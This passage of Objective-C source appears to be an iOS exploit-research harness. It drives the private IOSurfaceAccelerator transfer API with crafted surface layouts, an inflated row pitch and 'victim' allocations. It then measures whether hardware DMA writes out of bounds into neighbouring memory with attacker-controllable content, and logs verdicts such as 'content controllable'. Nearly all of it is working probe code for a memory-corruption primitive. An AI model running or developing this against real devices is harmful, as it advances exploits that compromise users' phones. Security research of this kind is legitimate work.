    uint8_t *wb = (uint8_t *)ios_get_base(W);
    uint8_t *vb = (uint8_t *)ios_get_base(V);
    if (!wb || !vb || walloc < gVictimAlloc) { LOG(@"M2S-WC-JUMP REFUSE wb=%p vb=%p walloc=0x%zx", wb, vb, walloc); CFRelease(V); CFRelease(W); return; }

    if (ios_lock(W, 0, NULL) == KERN_SUCCESS) { fill_pattern(wb, walloc); ios_unlock(W, 0, NULL); }
    if (ios_lock(V, 0, NULL) == KERN_SUCCESS) { memset(vb, 0x7E, valloc); ios_unlock(V, 0, NULL); }
    LOG(@"M2S-WC-JUMP W pattern over 0x%x data; V 0x7E over 0x%zx", CAL_DATA, valloc);

    do_transfer("jump", W, V, NULL);

    size_t last = (size_t)-1; int stable = 0;
    for (int t = 0; t < 30; t++) {
        sleep(1);
        if (ios_lock(W, 0, NULL) != KERN_SUCCESS) break;
        size_t pages = 0;
        for (size_t p = 0; p < gVictimAlloc / PAGE; p++)
            if (changed_bytes(wb + p * PAGE, 64, 0x5A) == 0) { /* untouched heuristic */ }
        // count pages whose first word is the magenta fill
        for (size_t p = 0; p < gVictimAlloc / PAGE; p++) {
            uint32_t w0; memcpy(&w0, wb + p * PAGE, 4);
            if (w0 == 0xffff00ffu) pages++;
        }
        ios_unlock(W, 0, NULL);
        if (pages == last && pages > 0) { if (++stable >= 2) { LOG(@"M2S-WC-JUMP DMA stable: %zu magenta pages after %d s", pages, t + 1); break; } }
        else { stable = 0; LOG(@"M2S-WC-JUMP t=%d s magenta pages=%zu", t + 1, pages); last = pages; }
    }

    if (ios_lock(W, 0, NULL) != KERN_SUCCESS) { LOG(@"M2S-WC-JUMP W lock FAILED (read)"); CFRelease(V); CFRelease(W); return; }
    size_t pages = 0, total = 0, first = (size_t)-1, lastb = 0, matches = 0, words = 0;
    for (size_t p = 0; p < gVictimAlloc / PAGE; p++) {
        size_t n = 0;
        for (size_t i = 0; i < PAGE; i++) {
            size_t off = p * PAGE + i;
            uint8_t exp;
            if (off < CAL_DATA) { size_t pix = off >> 2; uint32_t w = src_word((uint32_t)(pix % CAL_W), (uint32_t)((pix / CAL_W) % CAL_H)); exp = (uint8_t)((w >> (8 * (off & 3))) & 0xff); }
            else if (off < CAL_PLANE) exp = 0x11; else exp = 0x5A;
            if (wb[off] != exp) { n++; total++; if (first == (size_t)-1) first = off; lastb = off; }
        }
        if (n) {
            pages++;
            if (pages <= 4) {
                uint32_t *w = (uint32_t *)(wb + p * PAGE);
                LOG(@"M2S-WC-JUMP W page 0x%zx CHANGED %zu/%u words: %08x %08x %08x %08x",
                    p * PAGE, n, PAGE, w[0], w[1], w[2], w[3]);
            }
        }
    }
    for (size_t p = 0; p < gVictimAlloc / PAGE; p++) {
        uint32_t *w = (uint32_t *)(wb + p * PAGE);
        for (size_t q = 0; q < PAGE / 4; q++) {
            size_t o = p * PAGE + q * 4;
            uint8_t e0, e1, e2, e3;
            { size_t pix = o >> 2; uint32_t ww = src_word((uint32_t)(pix % CAL_W), (uint32_t)((pix / CAL_W) % CAL_H)); e0 = (uint8_t)(ww & 0xff); e1 = (uint8_t)((ww >> 8) & 0xff); e2 = (uint8_t)((ww >> 16) & 0xff); e3 = (uint8_t)((ww >> 24) & 0xff); }
            if (wb[o] != e0 || wb[o+1] != e1 || wb[o+2] != e2 || wb[o+3] != e3) {
                words++;
                uint32_t x, y;
                if (decode_word(w[q], &x, &y)) matches++;
            }
        }
    }
    LOG(@"M2S-WC-JUMP W DIFF total=%zu first=0x%zx last=0x%zx pages=%zu (alloc=0x%llx)",
        total, first, lastb, pages, (unsigned long long)gVictimAlloc);
    LOG(@"M2S-WC-JUMP W word decode: words-scanned=%zu src-pattern-matches=%zu", words, matches);
    ios_unlock(W, 0, NULL);
    LOG(@"M2S-WC-JUMP VERDICT %s", matches ? "written words invert to SOURCE -> content controllable"
                                             : (pages ? "written words are NOT the source -> constant/derived fill" : "no victim write observed"));
    CFRelease(V); CFRelease(W);
}

// ---------------------------------------------------------------------------
// lin: linear BGRA DST with the inflated pitch + type-3 SRC.
// ---------------------------------------------------------------------------
static void stageLin(void) {
    LOG(@"M2S-WC-LIN BEGIN V=LINEAR 16x1024 BGRA DST pitch=0x%llx, W=16x1024 type-3 SRC",
        (unsigned long long)gCalPitch);
    IOSurfaceRef V = make_linear(@"LIN-V-dst", CAL_W, CAL_H, 0, gCalPitch);
    IOSurfaceRef W = make_plane(@"LIN-W-src", CAL_W, CAL_H, 1024, 0, 0, 0);
    describe(@"LIN-V-dst", V);
    describe(@"LIN-W-src", W);
    if (!V || !W) { LOG(@"M2S-WC-LIN REFUSE"); if (V) CFRelease(V); if (W) CFRelease(W); return; }
    bind_surface(V);
    bind_surface(W);

    size_t valloc = ios_get_alloc ? ios_get_alloc(V) : 0;
    size_t walloc = ios_get_alloc ? ios_get_alloc(W) : 0;
    uint8_t *vb = (uint8_t *)ios_get_base(V);
    uint8_t *wb = (uint8_t *)ios_get_base(W);
    if (!vb || !wb) { LOG(@"M2S-WC-LIN REFUSE vb=%p wb=%p", vb, wb); CFRelease(V); CFRelease(W); return; }

    if (ios_lock(W, 0, NULL) == KERN_SUCCESS) { fill_pattern(wb, walloc); ios_unlock(W, 0, NULL); }
    if (ios_lock(V, 0, NULL) == KERN_SUCCESS) { memset(vb, 0x7E, valloc); ios_unlock(V, 0, NULL); }
    LOG(@"M2S-WC-LIN W pattern; V 0x7E over 0x%zx", valloc);

    do_transfer("lin", W, V, NULL);

    size_t last = (size_t)-1; int stable = 0;
    for (int t = 0; t < 24; t++) {
        usleep(250000);
        if (ios_lock(V, 0, NULL) != KERN_SUCCESS) break;
        size_t c = 0;
        for (int k = 0; k < 64; k++) c += changed_bytes(vb + (size_t)k * gCalPitch, 64, 0x7E);
        ios_unlock(V, 0, NULL);
        if (c == last) { if (++stable >= 6) { LOG(@"M2S-WC-LIN DMA stable: changed(row bytes)=%zu after %d ms", c, (t + 1) * 250); break; } }
        else { stable = 0; last = c; }
    }

    if (ios_lock(V, 0, NULL) != KERN_SUCCESS) { LOG(@"M2S-WC-LIN V lock FAILED"); CFRelease(V); CFRelease(W); return; }
    size_t srcm = 0, mag = 0;
    for (int k = 0; k < 64; k++) {
        uint32_t *w = (uint32_t *)(vb + (size_t)k * gCalPitch);
        size_t m = 0, mg = 0;
        for (int q = 0; q < 16; q++) { uint32_t x, y; if (decode_word(w[q], &x, &y)) m++; else if (w[q] == 0xffff00ffu) mg++; }
        srcm += m; mag += mg;
        if (k < 8) LOG(@"M2S-WC-LIN V row %d @0x%05x: %08x %08x %08x %08x src=%zu magenta=%zu",
                       k, k * 0x80000, w[0], w[1], w[2], w[3], m, mg);
    }
    LOG(@"M2S-WC-LIN V rows src-matches=%zu magenta=%zu", srcm, mag);
    ios_unlock(V, 0, NULL);
    LOG(@"M2S-WC-LIN VERDICT %s", srcm ? "linear DST carries SOURCE content" : "linear DST is still FILL");
    CFRelease(V); CFRelease(W);
}

// ---------------------------------------------------------------------------
int main(int argc, char **argv) {
    @autoreleasepool {
        NSMutableArray<NSString *> *stages = [NSMutableArray array];
        for (int i = 1; i < argc; i++) {
            if (!argv[i]) continue;
            if (strcmp(argv[i], "ctl") == 0 || strcmp(argv[i], "big") == 0 ||
                strcmp(argv[i], "jump") == 0 || strcmp(argv[i], "lin") == 0 ||
                strcmp(argv[i], "chain") == 0)
                [stages addObject:[NSString stringWithUTF8String:argv[i]]];
            if (strncmp(argv[i], "pitch=", 6) == 0) gCalPitch = strtoull(argv[i] + 6, NULL, 0);
            if (strncmp(argv[i], "walloc=", 7) == 0) gVictimAlloc = strtoull(argv[i] + 7, NULL, 0);
            if (strncmp(argv[i], "gap=", 4) == 0) gGapUs = strtoull(argv[i] + 4, NULL, 0);
        }
        if (stages.count == 0) [stages addObject:@"ctl"];

        logOpen();
        signal(SIGSEGV, onSignal); signal(SIGBUS, onSignal);
        signal(SIGILL, onSignal);  signal(SIGABRT, onSignal);

        LOG(@"M2S-WC-BEGIN stages=%@ device iOS 27.0", [stages componentsJoinedByString:@","]);

        void *ios = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW | RTLD_LOCAL);
        if (!ios) ios = RTLD_DEFAULT;
        void *ia = dlopen("/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator",
                          RTLD_NOW | RTLD_LOCAL);
        if (!ia) ia = RTLD_DEFAULT;
#define SYM(h, v, n) do { (v) = (typeof(v))dlsym(h, n); if (!(v)) (v) = (typeof(v))dlsym(RTLD_DEFAULT, n); } while (0)
        SYM(ios, ios_create,        "IOSurfaceCreate");
        SYM(ios, ios_get_id,        "IOSurfaceGetID");
        SYM(ios, ios_get_w,         "IOSurfaceGetWidth");
        SYM(ios, ios_get_h,         "IOSurfaceGetHeight");
        SYM(ios, ios_get_bpr,       "IOSurfaceGetBytesPerRow");
        SYM(ios, ios_get_alloc,     "IOSurfaceGetAllocSize");
        SYM(ios, ios_get_planes,    "IOSurfaceGetPlaneCount");
        SYM(ios, ios_get_plane_size,"IOSurfaceGetPlaneSize");
        SYM(ios, ios_get_plane_off, "IOSurfaceGetPlaneOffset");
        SYM(ios, ios_get_base,      "IOSurfaceGetBaseAddress");
        SYM(ios, ios_get_base_plane,"IOSurfaceGetBaseAddressOfPlane");
        SYM(ios, ios_get_comp_type, "IOSurfaceGetCompressionTypeOfPlane");
        SYM(ios, ios_get_addr_fmt,  "IOSurfaceGetAddressFormatOfPlane");
        SYM(ios, ios_get_wict,      "IOSurfaceGetWidthInCompressedTilesOfPlane");
        SYM(ios, ios_get_hict,      "IOSurfaceGetHeightInCompressedTilesOfPlane");
        SYM(ios, ios_get_bptd,      "IOSurfaceGetBytesPerTileDataOfPlane");
        SYM(ios, ios_get_bprtd,     "IOSurfaceGetBytesPerRowOfTileDataOfPlane");
        SYM(ios, ios_needs_bind,    "IOSurfaceNeedsBindAccel");
        SYM(ios, ios_bind_accel,    "IOSurfaceBindAccel");
        SYM(ios, ios_lock,          "IOSurfaceLock");
        SYM(ios, ios_unlock,        "IOSurfaceUnlock");
        SYM(ia,  ia_create,         "IOSurfaceAcceleratorCreate");
        SYM(ia,  ia_getsvc,         "IOSurfaceAcceleratorGetServiceObject");
        SYM(ia,  ia_transfer,       "IOSurfaceAcceleratorTransferSurface");
#undef SYM

        if (!ios_create || !ia_create) { LOG(@"M2S-WC REFUSE missing symbols"); return 3; }
        gAcc = NULL;
        uint64_t rc = ia_create(kCFAllocatorDefault, NULL, &gAcc);
        LOG(@"M2S-WC accel create rc=0x%08llx acc=%p", (unsigned long long)rc, (void *)gAcc);
        if (!gAcc) { LOG(@"M2S-WC REFUSE no accelerator"); return 3; }
        if (ia_getsvc) {
            uint32_t svc = 0, conn = 0;
            uint64_t g = ia_getsvc(gAcc, &svc, &conn);
            LOG(@"M2S-WC GetServiceObject rc=0x%08llx service=0x%x conn=0x%x",
                (unsigned long long)g, svc, conn);
        }

        for (NSString *st in stages) {
            if ([st isEqualToString:@"ctl"]) stageCtl();
            else if ([st isEqualToString:@"big"]) stageBig();
            else if ([st isEqualToString:@"jump"]) stageJump();
            else if ([st isEqualToString:@"lin"]) stageLin();
            else if ([st isEqualToString:@"chain"]) stageChain();
            LOG(@"M2S-WC ---- stage %@ done, transforms=%d ----", st, gTransforms);
        }

        LOG(@"M2S-WC-END transforms=%d (cap %d)", gTransforms, gCap);
        if (gAcc) CFRelease((CFTypeRef)gAcc);
    }
    return 0;
}
